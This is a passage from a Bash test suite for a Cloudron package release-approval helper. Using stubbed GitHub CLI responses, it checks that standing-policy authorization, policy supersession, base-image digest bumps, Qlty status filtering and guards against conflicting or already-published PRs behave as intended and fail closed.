		: >"${TEST_ROOT}/calls"
		output=$(release_policy_authorizes owner/app 7 "$head" 2>"${TEST_ROOT}/policy-err") || rc=$?
		[[ "$rc" -eq "$expected_rc" ]] || { printf 'FAIL policy %s rc=%s\n' "$case_name" "$rc"; cat "${TEST_ROOT}/policy-err"; return 1; }
		[[ "$expected_rc" -ne 0 || "$output" == 50 ]] || return 1
		# Authorization is read-only: no label, comment, close or edit writes.
		if grep -Eq '^gh (issue|pr) (close|edit|comment|merge)|^gh label' "${TEST_ROOT}/calls"; then return 1; fi
		printf 'PASS policy authorization %s rc=%s\n' "$case_name" "$rc"
		return 0
	}
	assert_policy verified 0
	# The compare base is the resolved main SHA, never the bare branch name.
	grep -q "^gh api repos/owner/app/compare/${MAIN_SHA}\.\.\.${HEAD_SHA}\$" "${TEST_ROOT}/calls"
	assert_policy mode_mismatch 1
	grep -q 'standing policy #50 does not apply (policy mode semver vs finding upstream-commit-' "${TEST_ROOT}/policy-err"
	assert_policy docker_tamper 1
	grep -q 'pinned file changes beyond version substitution' "${TEST_ROOT}/policy-err"
	assert_policy check_tamper 1
	grep -q 'check file changes beyond version substitution' "${TEST_ROOT}/policy-err"
	assert_policy swapped 1
	assert_policy revoked 1
	assert_policy finding_closed 1
	assert_policy auto_merge 1
	assert_policy maintainer_brake 1
	assert_policy no_release_hold 1
	assert_policy extra_file 1
	assert_policy pending 1
	assert_policy unsigned 1
	assert_policy stale 1
	assert_policy api_error 1
	assert_policy multiple 1
	assert_policy outsider 1
	assert_policy other_repo 1
	assert_policy none 1
	assert_policy verified 1 "$OTHER_SHA"
	(
		POLICY_MODE=pins
		POLICY_UPSTREAM='{"catalog_baseline":{"file":"test/published-catalog-manifests.sha256"}}'
		BASELINE_DIGEST=$(printf '{"a":2,"z":1}\n' | shasum -a 256)
		BASELINE_DIGEST="${BASELINE_DIGEST%% *}"
		assert_policy baseline_published 0
		grep -Fq "gh api repos/owner/app/contents/CloudronVersions.json?ref=${BASE_SHA}" "${TEST_ROOT}/calls"
		if grep -Fq "CloudronVersions.json?ref=${HEAD_SHA}" "${TEST_ROOT}/calls"; then exit 1; fi
		assert_policy baseline_unpublished 1
		assert_policy verified 0
		if grep -Fq 'contents/CloudronVersions.json' "${TEST_ROOT}/calls"; then exit 1; fi
	)

	(
		POLICY_MODE=commits
		POLICY_UPSTREAM=upstream/project
		BASE_MANIFEST="${BASE_MANIFEST//3.39.87/1234567}"
		HEAD_MANIFEST="${HEAD_MANIFEST//3.39.114/abcdef1}"
		BASE_DOCKERFILE="${BASE_DOCKERFILE//3.39.87/1234567}"
		HEAD_DOCKERFILE="${HEAD_DOCKERFILE//3.39.114/abcdef1}"
		BASE_CHECK="${BASE_CHECK//3.39.87/1234567}"
		HEAD_CHECK="${HEAD_CHECK//3.39.114/abcdef1}"
		assert_policy commit_ahead 0
		grep -Fq "gh api repos/upstream/project/compare/${OLD_UPSTREAM}...${NEW_UPSTREAM}" "${TEST_ROOT}/calls"
		assert_policy commit_diverged 1
		assert_policy commit_wrong_repo 1
		assert_policy commit_resolved_mismatch 1
		assert_policy commit_api_error 1
	)

	gh_create_issue() {
		local body=""
		body=$(</dev/stdin)
		printf '%s\n' "$body" >"${TEST_ROOT}/policy-body"
		printf 'create %s\n' "$*" >>"${TEST_ROOT}/calls"
		printf 'https://example.invalid/issue/50\n'
		return 0
	}
	gh_issue_edit_safe() {
		local body=""
		if [[ "$*" == '50 --repo owner/app --remove-label persistent' ]]; then
			printf 'issue-edit %s\n' "$*" >>"${TEST_ROOT}/calls"
			return 0
		fi
		body=$(</dev/stdin)
		[[ "$*" == '50 --repo owner/app --body-file -' || "$*" == '51 --repo owner/app --body-file -' ]] || return 9
		printf '%s\n' "$body" >"${TEST_ROOT}/policy-body"
		printf 'issue-edit %s\n' "$*" >>"${TEST_ROOT}/calls"
		return 0
	}
	release_authority() {
		return 0
	}
	expected_policy_output="https://example.invalid/issue/50"$'\n'"APPROVAL_COMMAND=${APPROVAL_PREFIX} approve issue 50 owner/app"
	export POLICY_CASE=create
	: >"${TEST_ROOT}/calls"
	[[ "$(release_policy_request owner/app)" == "$expected_policy_output" ]]
	grep -q -- '--label release-standing-policy --label persistent --label no-auto-dispatch' "${TEST_ROOT}/calls"
	grep -q '^gh label create release-standing-policy --repo owner/app ' "${TEST_ROOT}/calls"
	grep -q '^gh label create persistent --repo owner/app ' "${TEST_ROOT}/calls"
	[[ "$(release_policy_metadata "$(<"${TEST_ROOT}/policy-body")" owner/app)" == "$POLICY_JSON" ]]
	grep -qF "Maintainer command: \`${APPROVAL_PREFIX} approve issue 50 owner/app\`" "${TEST_ROOT}/policy-body"
	grep -qx -- '<!-- aidevops:cloudron-release-policy v1 -->' "${TEST_ROOT}/policy-body"
	printf 'PASS policy request creates a finalized, parseable approval-only policy issue\n'
	export POLICY_CASE=verified
	: >"${TEST_ROOT}/calls"
	[[ "$(release_policy_request owner/app)" == "$expected_policy_output" ]]
	if grep -Eq '^(create |issue-edit )|^verify ' "${TEST_ROOT}/calls"; then exit 1; fi
	printf 'PASS repeated policy request is read-only\n'
	export POLICY_CASE=unfinished
	: >"${TEST_ROOT}/calls"
	[[ "$(release_policy_request owner/app)" == "$expected_policy_output" ]]
	grep -q '^issue-edit 50 ' "${TEST_ROOT}/calls"
	printf 'PASS interrupted unsigned policy request is finalized\n'
	export POLICY_CASE=create
	: >"${TEST_ROOT}/calls"
	[[ "$(release_policy_request owner/app commits upstream/project)" == "$expected_policy_output" ]]
	release_policy_metadata "$(<"${TEST_ROOT}/policy-body")" owner/app |
		jq -e '.upstream_mode == "commits" and .upstream_repository == "upstream/project"' >/dev/null
	grep -q 'commits have no major boundary' "${TEST_ROOT}/policy-body"
	grep -q 'Maintainer command:' "${TEST_ROOT}/policy-body"
	printf 'PASS commit policy creation records the signed upstream, ancestry rule and signing command\n'
	# Migration may finalize an unsigned policy, but must never edit a signed,
	# stale or unverifiable legacy semver policy to expand its authorization.
	for POLICY_CASE in verified stale api_error; do
		export POLICY_CASE
		: >"${TEST_ROOT}/calls"
		if release_policy_request owner/app commits upstream/project 2>/dev/null; then exit 1; fi
		if grep -q '^issue-edit ' "${TEST_ROOT}/calls"; then exit 1; fi
	done
	export POLICY_CASE=unsigned
	: >"${TEST_ROOT}/calls"
	[[ "$(release_policy_request owner/app commits upstream/project)" == "$expected_policy_output" ]]
	grep -q '^issue-edit 50 ' "${TEST_ROOT}/calls"
	release_policy_metadata "$(<"${TEST_ROOT}/policy-body")" owner/app |
		jq -e '.upstream_mode == "commits" and .upstream_repository == "upstream/project"' >/dev/null
	printf 'PASS only an unsigned legacy policy can be finalized as a new commit policy for signing\n'
	# GH#39805: a signed policy is only replaced with --supersede.
	eval "$(declare -f gh | sed '1s/^gh/gh_policy_stub/')"
	gh() {
		if [[ "${1:-}" == issue && "${2:-}" == close ]]; then
			printf 'gh %s\n' "$*" >>"${TEST_ROOT}/calls"
			return 0
		fi
		gh_policy_stub "$@"
	}
	export POLICY_CASE=verified
	: >"${TEST_ROOT}/calls"
	# GH#43600 / GH#43606: exercise the CLI parser, including --base-image-updates.
	policy_args=(policy-request owner/app --zero-minor-routine --base-image-updates pins "$PINS_JSON")
	refusal=$(main "${policy_args[@]}" 2>&1) && exit 1
	[[ "$refusal" == *'--supersede'* ]] || exit 1
	if grep -Eq '^(create |issue-edit )|issue close' "${TEST_ROOT}/calls"; then exit 1; fi
	cp "${TEST_ROOT}/calls" "${TEST_ROOT}/policy-reads"
	: >"${TEST_ROOT}/calls"
	dry=$(main "${policy_args[@]}" --supersede --dry-run) || exit 1
	[[ "$dry" == *'Dry run: would remove persistent'*"mode=pins upstream=$PINS_JSON zero_minor=routine base_image_updates=true"* ]] || exit 1
	cmp "${TEST_ROOT}/policy-reads" "${TEST_ROOT}/calls" || exit 1
	: >"${TEST_ROOT}/calls"
	superseded=$(main "${policy_args[@]}" --supersede) || exit 1
	[[ "$superseded" == *'SUPERSEDED='* ]] || exit 1
	grep -q '^gh issue close 50 --repo owner/app --reason not planned' "${TEST_ROOT}/calls"
	grep -q '^create ' "${TEST_ROOT}/calls"
	grep -q '^issue-edit 50 ' "${TEST_ROOT}/calls"
	release_policy_metadata "$(<"${TEST_ROOT}/policy-body")" owner/app |
		jq -e '.zero_minor == "routine" and .base_image_updates == true and .registry_images == ["ghcr.io/up/svc"]' >/dev/null
	printf 'PASS --supersede replaces a signed policy; refusal and dry-run are non-mutating\n'
	: >"${TEST_ROOT}/calls"
	if release_policy_request owner/app commits '../unsafe' 2>/dev/null; then exit 1; fi
	if grep -Eq '^(create |issue-edit )' "${TEST_ROOT}/calls"; then exit 1; fi
	gh() {
		printf 'gh %s\n' "$*" >>"${TEST_ROOT}/calls"
		# A non-canonical body that still carries the maintainer command.
		jq -cn --argjson a "$(policy_issue_json 50 OWNER)" '[$a | .body |= sub("Dockerfile"; "start.sh")]'
		return 0
	}
	for POLICY_CASE in verified stale api_error; do
		export POLICY_CASE
		: >"${TEST_ROOT}/calls"
		if release_policy_request owner/app 2>/dev/null; then exit 1; fi
		if grep -q '^issue-edit ' "${TEST_ROOT}/calls"; then exit 1; fi
	done
	printf 'PASS a non-canonical signed, stale or unverifiable policy body is never rewritten or offered for signing\n'
)

# GH#43606: end-to-end release_policy_authorizes with compatibility finding,
# CLOUDRON_PINNED_BASE_IMAGE binding, digest substitution, and catalog_baseline.
(
	# shellcheck source=../cloudron-release-approval-helper.sh
	source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
	SCRIPT_DIR="$SOURCE_DIR"
	BASE_SHA=cccccccccccccccccccccccccccccccccccccccc
	MAIN_SHA=dddddddddddddddddddddddddddddddddddddddd
	OLD_BASE_DIGEST="sha256:$(printf 'a%.0s' {1..64})"
	NEW_BASE_DIGEST="sha256:$(printf 'b%.0s' {1..64})"
	CLOUDRON_PINNED_BASE_IMAGE="cloudron/base:6.0.2@${NEW_BASE_DIGEST}"
	BI_BASELINE_DIGEST=$(jq -cS '.' <<<'{"a":2,"z":1}' | shasum -a 256 | awk '{print $1}')
	release_verify() { printf 'VERIFIED\n'; return 0; }
	release_checks() { printf '[{"name":"preflight","bucket":"pass"}]\n'; return 0; }
	release_registry_digest() {
		[[ "$1" == docker.io/cloudron/base && "$2" == 6.0.2 ]] || return 1
		printf '%s\n' "$NEW_BASE_DIGEST"
		return 0
	}
	BI_OPT_IN=true
	BI_ISSUE_NAMES_PIN=true
	gh() {
		local cmd="$1" target="${2:-}"
		case "$cmd $target" in
		'api repos/owner/app/issues?state=open&labels=release-standing-policy&per_page=100')
			local body=''
			body=$(release_policy_body owner/app "Maintainer command: \`sudo aidevops approve issue 50 owner/app\`" pins '{"catalog_baseline":{"file":"test/published-catalog-manifests.sha256"}}' false "$BI_OPT_IN")
			jq -cn --arg body "$body" '[{number:50,html_url:"https://example.invalid/50",author_association:"OWNER",body:$body,state:"open",closed_at:null,updated_at:"2026-12-23T00:00:00Z",labels:[{name:"release-standing-policy"}]}]'
			;;
		'api repos/owner/app/issues/50')
			local body=''
			body=$(release_policy_body owner/app "Maintainer command: \`sudo aidevops approve issue 50 owner/app\`" pins '{"catalog_baseline":{"file":"test/published-catalog-manifests.sha256"}}' false "$BI_OPT_IN")
			jq -cn --arg body "$body" '{number:50,html_url:"https://example.invalid/50",author_association:"OWNER",body:$body,state:"open",closed_at:null,updated_at:"2026-12-23T00:00:00Z",labels:[{name:"release-standing-policy"}]}'
			;;
		'api repos/owner/app/pulls/7')
			jq -cn --arg head "$HEAD_SHA" '{state:"open",closed_at:null,merged:false,draft:false,author_association:"OWNER",head:{sha:$head,repo:{full_name:"owner/app"}},base:{ref:"main",repo:{full_name:"owner/app"}},auto_merge:null,labels:[{name:"release-approval-required"},{name:"hold-for-review"}]}'
			;;
		'pr view') jq -cn --arg head "$HEAD_SHA" '{closingIssuesReferences:[{number:31}],headRefOid:$head}' ;;
		'api repos/owner/app/issues/31')
			local ref_text="Update to ${CLOUDRON_PINNED_BASE_IMAGE}"
			[[ "$BI_ISSUE_NAMES_PIN" == true ]] || ref_text='Fix packagerUrl metadata drift only'
			jq -cn --arg ref "$ref_text" '{state:"open",pull_request:null,author_association:"OWNER",body:("Audit\n<!-- aidevops:cloudron-package-monitor compatibility-12345 -->\n" + $ref + "\n")}'
			;;
		'api repos/owner/app/git/ref/heads/main') printf '%s\n' "$MAIN_SHA" ;;
		"api repos/owner/app/compare/${MAIN_SHA}...${HEAD_SHA}")
			jq -cn --arg base "$BASE_SHA" '{merge_base_commit:{sha:$base},files:[
				{filename:"CHANGELOG",status:"modified",additions:3,deletions:0},
				{filename:"CloudronManifest.json",status:"modified",additions:1,deletions:1},
				{filename:"Dockerfile",status:"modified",additions:1,deletions:1},
				{filename:"test/package-test.sh",status:"modified",additions:2,deletions:2},
				{filename:"test/published-catalog-manifests.sha256",status:"modified",additions:1,deletions:0}]}'
			;;
		'api repos/owner/app/contents/'*)
			local rel="${target#repos/owner/app/contents/}" path='' ref=''
			path="${rel%%\?ref=*}"
			ref="${rel##*\?ref=}"
			case "${path}@${ref}" in
			"CloudronManifest.json@${BASE_SHA}") b64 '{"id":"io.example.app","version":"0.3.6","upstreamVersion":"1.0.21","changelog":"file://CHANGELOG"}' ;;
			"CloudronManifest.json@${HEAD_SHA}") b64 '{"id":"io.example.app","version":"0.3.7","upstreamVersion":"1.0.21","changelog":"file://CHANGELOG"}' ;;
			"Dockerfile@${BASE_SHA}") b64 "FROM cloudron/base:6.0.1@${OLD_BASE_DIGEST}"$'\n' ;;
			"Dockerfile@${HEAD_SHA}") b64 "FROM cloudron/base:6.0.2@${NEW_BASE_DIGEST}"$'\n' ;;
			"test/package-test.sh@${BASE_SHA}") b64 $'main() {\n\tjq -e \'.version == "0.3.6"\' m || return 1\n\tassert_contains Dockerfile "FROM cloudron/base:6.0.1@'"${OLD_BASE_DIGEST}"$'" || return 1\n}\n' ;;
			"test/package-test.sh@${HEAD_SHA}") b64 $'main() {\n\tjq -e \'.version == "0.3.7"\' m || return 1\n\tassert_contains Dockerfile "FROM cloudron/base:6.0.2@'"${NEW_BASE_DIGEST}"$'" || return 1\n}\n' ;;
			"CloudronVersions.json@${BASE_SHA}") b64 '{"versions":{"0.3.6":{"publishState":"published","manifest":{"z":1,"a":2}}}}' ;;
			"test/published-catalog-manifests.sha256@${BASE_SHA}") b64 $'0.3.5 prev\n' ;;
			"test/published-catalog-manifests.sha256@${HEAD_SHA}") b64 $'0.3.5 prev\n0.3.6 '"${BI_BASELINE_DIGEST}"$'\n' ;;
			*) return 1 ;;
			esac
			printf '\n'
			;;
		*) return 1 ;;
		esac
		return 0
	}
	[[ "$(release_policy_authorizes owner/app 7 "$HEAD_SHA")" == 50 ]] || { printf 'FAIL release_policy_authorizes base bump with catalog_baseline\n'; exit 1; }
	printf 'PASS release_policy_authorizes authorizes compatibility base bump with digest substitution and catalog_baseline\n'
	BI_ISSUE_NAMES_PIN=false
	if release_policy_authorizes owner/app 7 "$HEAD_SHA" >/dev/null 2>&1; then
		printf 'FAIL compatibility issue without CLOUDRON_PINNED_BASE_IMAGE was authorized\n'
		exit 1
	fi
	printf 'PASS release_policy_authorizes fails closed when compatibility issue omits CLOUDRON_PINNED_BASE_IMAGE\n'
	BI_ISSUE_NAMES_PIN=true
	BI_OPT_IN=false
	if release_policy_authorizes owner/app 7 "$HEAD_SHA" >/dev/null 2>&1; then
		printf 'FAIL compatibility base bump authorized without base_image_updates opt-in\n'
		exit 1
	fi
	printf 'PASS release_policy_authorizes fails closed without base_image_updates opt-in\n'
	# Compatibility fingerprints must never match upstream-supersession predicates.
	! release_finding_on_main compatibility-12345 1.0.21 || exit 1
	! release_finding_newer 40 upstream-v2.0.0 31 compatibility-12345 || exit 1
	! release_finding_newer 40 compatibility-99999 31 compatibility-12345 || exit 1
	printf 'PASS compatibility findings stay isolated from upstream supersession\n'
)

# GH#42895: verified non-required Qlty bot usage/out-of-minutes commit statuses
# pass release_checks; required checks, real findings and spoofed creators fail.
(
	# shellcheck source=../cloudron-release-approval-helper.sh
	source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
	qlty_status_case() {
		local label="$1" expected_rc="$2" status_json="$3" rc=0
		gh() {
			jq -cn --arg head "$HEAD_SHA" --argjson status "$status_json" '
				def run($name; $state): {__typename:"CheckRun",name:$name,status:"COMPLETED",conclusion:$state,startedAt:"2026-01-01T00:00:00Z",detailsUrl:"",checkSuite:{workflowRun:{event:"pull_request",workflow:{name:"Cloudron Catalog Publication"}}}};
				[{data:{repository:{pullRequest:{commits:{nodes:[{commit:{oid:$head,statusCheckRollup:{contexts:{pageInfo:{hasNextPage:false},
					nodes:[run("preflight"; "SUCCESS"), run("publish"; "SKIPPED"), $status]}}}}]}}}}}]'
			return 0
		}
		release_checks owner/app 7 "$HEAD_SHA" >/dev/null || rc=$?
		[[ "$rc" -eq "$expected_rc" ]] || {
			printf 'FAIL qlty status %s rc=%s expected=%s\n' "$label" "$rc" "$expected_rc"
			return 1
		}
		printf 'PASS qlty status %s rc=%s\n' "$label" "$rc"
		return 0
	}
	qlty_status_case "non-required qlty usage pending passes" 0 \
		'{"__typename":"StatusContext","context":"qlty usage","state":"PENDING","description":"You have used 85% of your analysis minutes this period.","targetUrl":"","createdAt":"2026-01-01T00:00:00Z","isRequired":false,"creator":{"__typename":"Bot","login":"qltysh"}}'
	qlty_status_case "non-required qlty check out of minutes ERROR passes" 0 \
		'{"__typename":"StatusContext","context":"qlty check","state":"ERROR","description":"Qlty did not run because you are out of minutes.","targetUrl":"https://qlty.sh","createdAt":"2026-01-01T00:00:00Z","isRequired":false,"creator":{"__typename":"Bot","login":"qltysh"}}'
	qlty_status_case "non-required qlty check out of analysis minutes FAILURE passes" 0 \
		'{"__typename":"StatusContext","context":"qlty check","state":"FAILURE","description":"Out of analysis minutes.","targetUrl":"","createdAt":"2026-01-01T00:00:00Z","isRequired":false,"creator":{"__typename":"Bot","login":"qltysh[bot]"}}'
	qlty_status_case "required qlty usage pending still blocks" 1 \
		'{"__typename":"StatusContext","context":"qlty usage","state":"PENDING","description":"You have used 85% of your analysis minutes this period.","targetUrl":"","createdAt":"2026-01-01T00:00:00Z","isRequired":true,"creator":{"__typename":"Bot","login":"qltysh"}}'
	qlty_status_case "required qlty check out of minutes still blocks" 1 \
		'{"__typename":"StatusContext","context":"qlty check","state":"ERROR","description":"Qlty did not run because you are out of minutes.","targetUrl":"","createdAt":"2026-01-01T00:00:00Z","isRequired":true,"creator":{"__typename":"Bot","login":"qltysh"}}'
	qlty_status_case "spoofed user creator out of minutes still blocks" 1 \
		'{"__typename":"StatusContext","context":"qlty check","state":"ERROR","description":"Qlty did not run because you are out of minutes.","targetUrl":"","createdAt":"2026-01-01T00:00:00Z","isRequired":false,"creator":{"__typename":"User","login":"attacker"}}'
	qlty_status_case "spoofed other-bot creator out of minutes still blocks" 1 \
		'{"__typename":"StatusContext","context":"qlty check","state":"ERROR","description":"Qlty did not run because you are out of minutes.","targetUrl":"","createdAt":"2026-01-01T00:00:00Z","isRequired":false,"creator":{"__typename":"Bot","login":"other-bot"}}'
	qlty_status_case "real qlty check finding still blocks" 1 \
		'{"__typename":"StatusContext","context":"qlty check","state":"FAILURE","description":"3 lint issues found.","targetUrl":"","createdAt":"2026-01-01T00:00:00Z","isRequired":false,"creator":{"__typename":"Bot","login":"qltysh"}}'

	# GH#42895: release_not_routine_reason strips APPROVAL_REASON noise and
	# surfaces the explicit NOT_ROUTINE diagnostic; check-policy exposes it cleanly.
	release_authority() { return 0; }
	release_pr() { jq -cn --arg head "$HEAD_SHA" '{head:{sha:$head}}'; return 0; }
	release_policy_authorizes() {
		printf 'APPROVAL_REASON: exact-snapshot\n' >&2
		printf 'NOT_ROUTINE: PR #7 has no open trusted upstream finding\n' >&2
		return 1
	}
	reason=$(release_not_routine_reason owner/app 7 "$HEAD_SHA")
	[[ "$reason" == 'NOT_ROUTINE: PR #7 has no open trusted upstream finding' ]] || {
		printf 'FAIL not-routine reason leaked noise: %s\n' "$reason"
		exit 1
	}
	rc=0
	cp_out=$(main check-policy owner/app 7) || rc=$?
	[[ "$rc" -eq 1 && "$cp_out" == 'NOT_ROUTINE: PR #7 has no open trusted upstream finding' ]] || {
		printf 'FAIL check-policy non-routine rc=%s out=%s\n' "$rc" "$cp_out"
		exit 1
	}
	release_policy_authorizes() {
		printf '50\n'
		return 0
	}
	cp_out=$(main check-policy owner/app 7) || exit 1
	[[ "$cp_out" == 'ROUTINE_BUMP (standing policy #50)' ]] || {
		printf 'FAIL check-policy routine out=%s\n' "$cp_out"
		exit 1
	}
	printf 'PASS check-policy and release_not_routine_reason filter APPROVAL_REASON noise\n'

	# GH#42895: release_retry_interrupted skips worker PRs already evaluated by
	# release_reconcile_held in the same pass (no duplicate checks/log line).
	: >"${TEST_ROOT}/calls"
	release_held_worker_prs() { printf '[{"number":7,"headRefOid":"%s","labels":[{"name":"release-approval-required"},{"name":"origin:worker"}],"closingIssuesReferences":[{"number":30}]}]\n' "$HEAD_SHA"; }
	release_contents() { printf '{"upstreamVersion":"1.0.0"}\n'; }
	release_held_findings() { printf '[{"number":7,"head":"%s","finding":"30","fingerprint":"upstream-v2.0.0","finding_state":"open","on_main":false}]\n' "$HEAD_SHA"; }
	release_issues() { printf '[]\n'; }
	release_checks() { printf 'checks %s\n' "$2" >>"${TEST_ROOT}/calls"; return 1; }
	gh() {
		if [[ "${1:-}" == "pr" && "${2:-}" == "list" ]]; then
			printf '[{"number":7,"isDraft":false,"isCrossRepository":false}]\n'
			return 0
		fi
		return 1
	}
	release_reconcile_held owner/app false '[]' >/dev/null 2>&1 || true
	release_retry_interrupted owner/app false >/dev/null 2>&1 || true
	check_calls=$(grep -c '^checks 7$' "${TEST_ROOT}/calls" || true)
	[[ "$check_calls" -eq 1 ]] || {
		printf 'FAIL expected 1 checks call across reconcile+retry, got %s\n' "$check_calls"
		exit 1
	}
	printf 'PASS release_retry_interrupted skips worker PRs already evaluated by release_reconcile_held\n'
)

# GH#43603: release_request refuses DIRTY PRs and already-published / non-newer
# versions; process --apply skips such held PRs cleanly without issue churn.
(
	# shellcheck source=../cloudron-release-approval-helper.sh
	source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
	REPOS_FILE="${TEST_ROOT}/repos-43603.json"
	printf '%s\n' '{"initialized_repos":[{"slug":"owner/app","app_type":"cloudron-package"}]}' >"$REPOS_FILE"
	SCRIPT_DIR="$TEST_ROOT"
	release_authority() { return 0; }
	release_runtime_testing_precheck() { return 0; }
	release_publication_preflight() { return 0; }
	release_checks() { printf '[{"name":"preflight","bucket":"pass","link":""}]\n'; return 0; }
	release_request_threads_clear() { return 0; }
	release_ensure_labels() { return 0; }
	release_issues() { printf '[]\n'; return 0; }
	release_retired_since() { return 0; }
	release_supersede_older() { return 0; }
	gh_pr_edit_safe() { printf 'pr-edit %s\n' "$*" >>"${TEST_ROOT}/calls-43603"; return 0; }
	gh_create_issue() {
		cat >/dev/null
		printf 'create-issue %s\n' "$*" >>"${TEST_ROOT}/calls-43603"
		printf 'https://example.com/issue/99\n'
		return 0
	}
	gh_issue_edit_safe() { cat >/dev/null; return 0; }
	release_pr() {
		jq -cn --arg head "$HEAD_SHA" --arg mode "$GUARD_MODE" '
			{head:{sha:$head,repo:{full_name:"owner/app"}},base:{ref:"main",repo:{full_name:"owner/app"}},
			 state:"open",merged:false,draft:false,labels:[{name:"release-approval-required"},{name:"hold-for-review"}],auto_merge:null}
			| if $mode == "dirty_false" then . + {mergeable:false,mergeable_state:"clean"}
			  elif $mode == "dirty_state" then . + {mergeable:true,mergeable_state:"dirty"}
			  elif $mode == "mergeable_null" then . + {mergeable:null,mergeable_state:"unknown"}
			  else . + {mergeable:true,mergeable_state:"clean"} end'
		return 0
	}
	release_contents() {
		local path="$2" ref="$3"
		case "${path}@${ref}" in
		"CloudronManifest.json@${HEAD_SHA}")
			printf '{"version":"0.1.24","upstreamVersion":"1.0.0","changelog":"file://CHANGELOG"}\n'
			;;
		'CloudronManifest.json@main')
			case "$GUARD_MODE" in
			version_equal) printf '{"version":"0.1.24","upstreamVersion":"1.0.0"}\n' ;;
			version_older) printf '{"version":"0.1.26","upstreamVersion":"1.0.2"}\n' ;;
			*) printf '{"version":"0.1.23","upstreamVersion":"1.0.0"}\n' ;;
			esac
			;;
		'CloudronVersions.json@main')
			case "$GUARD_MODE" in
			version_published) printf '{"versions":{"0.1.23":{},"0.1.24":{}}}\n' ;;
			catalog_404) printf 'gh: Not Found (HTTP 404)\n' >&2; return 1 ;;
			catalog_500) printf 'gh: server error (HTTP 500)\n' >&2; return 1 ;;
			*) printf '{"versions":{"0.1.23":{}}}\n' ;;
			esac
			;;
		"CHANGELOG@${HEAD_SHA}")
			printf '[0.1.24]\n* Base image bump\n'
			;;
		*) return 1 ;;
		esac
		return 0
	}
	assert_guard_refuses() {
		local mode="$1" expected_rc="$2" expected_msg="$3" out="" rc=0
		GUARD_MODE="$mode"
		: >"${TEST_ROOT}/calls-43603"
		out=$(release_request owner/app 101 2>&1) || rc=$?
		[[ "$rc" -eq "$expected_rc" && "$out" == *"$expected_msg"* ]] || {
			printf 'FAIL 43603 %s rc=%s out=%s\n' "$mode" "$rc" "$out" >&2
			exit 1
		}
		[[ ! -s "${TEST_ROOT}/calls-43603" ]] || {
			printf 'FAIL 43603 %s wrote unexpected mutations\n' "$mode" >&2
			exit 1
		}
		printf 'PASS 43603 request refuses %s\n' "$mode"
		return 0
	}
	assert_guard_refuses dirty_false 5 'is conflicting'
	assert_guard_refuses dirty_state 5 'is conflicting'
	assert_guard_refuses version_equal 5 'is not newer than main CloudronManifest.json version 0.1.24'
	assert_guard_refuses version_older 5 'is not newer than main CloudronManifest.json version 0.1.26'
	assert_guard_refuses version_published 5 'is already published in CloudronVersions.json on main'
	assert_guard_refuses catalog_500 1 'Unable to read main CloudronVersions.json'

	# Transient mergeable=null/unknown and missing initial CloudronVersions.json (404) succeed.
	for mode in mergeable_null catalog_404; do
		GUARD_MODE="$mode"
		: >"${TEST_ROOT}/calls-43603"
		release_request owner/app 101 >/dev/null || {
			printf 'FAIL 43603 %s should succeed\n' "$mode" >&2
			exit 1
		}
		grep -q '^create-issue ' "${TEST_ROOT}/calls-43603" || {
			printf 'FAIL 43603 %s did not create request\n' "$mode" >&2
			exit 1
		}
		printf 'PASS 43603 request allows %s\n' "$mode"
	done

	# process --apply skips held non-upstream dirty or already-published PRs
	# across both release_reconcile_held (worker PR #101) and release_retry_interrupted (human PR #102).
	gh() {
		if [[ "${1:-}" == "pr" && "${2:-}" == "list" ]]; then
			if [[ "$*" == *origin:worker* || "$*" == *closingIssuesReferences* ]]; then
				printf '[{"number":101,"isDraft":false,"isCrossRepository":false,"headRefOid":"%s","labels":[{"name":"release-approval-required"},{"name":"origin:worker"}],"closingIssuesReferences":[]}]\n' "$HEAD_SHA"
			else
				printf '[{"number":101,"isDraft":false,"isCrossRepository":false},{"number":102,"isDraft":false,"isCrossRepository":false}]\n'
			fi
			return 0
		fi
		return 1
	}
	for mode in dirty_state version_published version_older; do
		GUARD_MODE="$mode"
		: >"${TEST_ROOT}/calls-43603"
		out=$(release_process true owner/app 2>&1) || {
			printf 'FAIL 43603 process --apply failed for %s: %s\n' "$mode" "$out" >&2
			exit 1
		}
		[[ ! -s "${TEST_ROOT}/calls-43603" ]] || {
			printf 'FAIL 43603 process --apply created issue for %s\n' "$mode" >&2
			exit 1
		}
		[[ "$out" == *'owner/app PR #101: release approval request skipped'* &&
			"$out" == *'owner/app PR #102: release approval request skipped'* ]] || {
			printf 'FAIL 43603 process --apply missing skip diagnostics for %s: %s\n' "$mode" "$out" >&2
			exit 1
		}
		printf 'PASS 43603 process --apply skips %s held PRs without issue churn\n' "$mode"
	done
)
